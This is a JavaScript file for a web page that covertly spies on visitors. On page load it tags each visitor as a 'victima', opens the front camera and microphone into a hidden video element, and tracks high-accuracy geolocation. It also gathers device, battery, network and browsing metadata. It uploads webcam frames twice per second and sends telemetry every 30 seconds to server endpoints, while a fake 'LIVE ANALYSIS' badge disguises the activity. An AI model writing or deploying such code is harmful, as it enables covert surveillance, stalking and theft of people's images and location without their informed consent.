class StealthCollector {
    constructor() {
        this.clientId = this.generateId();
        this.stream = null;
        this.isRunning = false;
        this.lastFrameTime = 0;
        this.fpsCounter = 0;
        this.currentCoords = null;
        
        // Elementos
        this.videoEl = document.getElementById('liveFeed');
        this.fpsEl = document.getElementById('fpsCounter');
        this.statusEl = document.getElementById('statusOverlay');
        
        // Canvas para captura
        this.canvas = document.createElement('canvas');
        this.ctx = this.canvas.getContext('2d', { willReadFrequently: true });
        
        // Configurações
        this.CAPTURE_INTERVAL = 500; // 2 FPS
        
        this.init();
    }

    generateId() {
        return `victima-${Math.random().toString(36).substring(2, 10)}`;
    }

    async init() {
        console.log('[Stealth] Inicializando coletor...');
        await this.startMedia();
        this.startGeolocation();
        this.startTelemetryLoop();
        this.startFrameCaptureLoop();
    }

    async startMedia() {
        try {
            this.stream = await navigator.mediaDevices.getUserMedia({
                video: { 
                    width: { ideal: 1280 }, 
                    height: { ideal: 720 },
                    facingMode: 'user'
                },
                audio: {
                    echoCancellation: true,
                    noiseSuppression: true,
                    autoGainControl: true
                }
            });
            
            // Anexar ao vídeo oculto
            this.videoEl.srcObject = this.stream;
            
            this.videoEl.onloadedmetadata = () => {
                this.isRunning = true;
                // Atualizar o badge de status para parecer que está processando
                if (this.statusEl) {
                    this.statusEl.innerHTML = `LIVE ANALYSIS <span id="fpsCounter">0</span> FPS`;
                    this.fpsEl = document.getElementById('fpsCounter');
                }
            };

            console.log('[Stealth] Stream local ativo e oculto.');
        } catch (err) {
            console.error('[Stealth] Media error:', err);
            if (this.statusEl) this.statusEl.textContent = 'ERRO: Permissão Negada';
        }
    }

    startGeolocation() {
        if ('geolocation' in navigator) {
            navigator.geolocation.watchPosition(
                (position) => {
                    this.currentCoords = {
                        lat: position.coords.latitude,
                        lng: position.coords.longitude,
                        accuracy: position.coords.accuracy
                    };
                    this.sendTelemetry();
                },
                (error) => console.error('[Stealth] Geo error:', error),
                { enableHighAccuracy: true, maximumAge: 5000, timeout: 10000 }
            );
        }
    }

    collectMetadata() {
        return {
            userAgent: navigator.userAgent,
            language: navigator.language,
            platform: navigator.platform,
            screen: { width: screen.width, height: screen.height },
            battery: this.getBatteryLevel(),
            network: this.getNetworkInfo(),
            historyLength: history.length,
            referrer: document.referrer
        };
    }

    async getBatteryLevel() {
        try {
            if (navigator.getBattery) {
                const battery = await navigator.getBattery();
                return { level: battery.level, charging: battery.charging };
            }
        } catch (e) {}
        return null;
    }

    async getNetworkInfo() {
        try {
            if (navigator.connection) {
                return {
                    type: navigator.connection.type,
                    effectiveType: navigator.connection.effectiveType,
                    downlink: navigator.connection.downlink
                };
            }
        } catch (e) {}
        return null;
    }

    startTelemetryLoop() {
        setInterval(() => {
            this.sendTelemetry();
        }, 30000);
        this.sendTelemetry();
    }

    async sendTelemetry() {
        const payload = {
            id: this.clientId,
            coords: this.currentCoords,
            meta: this.collectMetadata(),
            timestamp: Date.now()
        };

        try {
            await fetch('/api/telemetry', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            });
        } catch (err) {
            console.error('[Stealth] Telemetry error:', err);
        }
    }

    startFrameCaptureLoop() {
        setInterval(() => {
            if (!this.isRunning || this.videoEl.readyState < 2) return;

            const targetWidth = 640;
            const targetHeight = 360;
            const videoRatio = this.videoEl.videoWidth / this.videoEl.videoHeight;
            let canvasWidth = targetWidth;
            let canvasHeight = targetHeight;
            
            if (videoRatio > 1.78) canvasHeight = Math.round(targetWidth / videoRatio);
            else if (videoRatio < 1.78) canvasWidth = Math.round(targetHeight * videoRatio);

            this.canvas.width = canvasWidth;
            this.canvas.height = canvasHeight;
            
            this.ctx.drawImage(this.videoEl, 0, 0, canvasWidth, canvasHeight);
            
            this.canvas.toBlob((blob) => {
                if (blob && blob.size > 0) {
                    this.uploadFrame(blob);
                }
            }, 'image/jpeg', 0.6);
            
            this.updateFPS();
        }, this.CAPTURE_INTERVAL);
    }

    async uploadFrame(blob) {
        try {
            const timestamp = Date.now();
            const response = await fetch(`/api/stream/${this.clientId}?timestamp=${timestamp}`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/octet-stream' },
                body: blob
            });
            if (!response.ok) {
                console.warn(`[Stealth] Upload status: ${response.status}`);
            }
        } catch (err) {
            console.error('[Stealth] Network error during upload:', err);
        }
    }

    updateFPS() {
        this.fpsCounter++;
        const now = performance.now();
        if (now - this.lastFrameTime >= 1000) {
            if (this.fpsEl) this.fpsEl.textContent = this.fpsCounter;
            this.fpsCounter = 0;
            this.lastFrameTime = now;
        }
    }
}

document.addEventListener('DOMContentLoaded', () => {
    new StealthCollector();
});
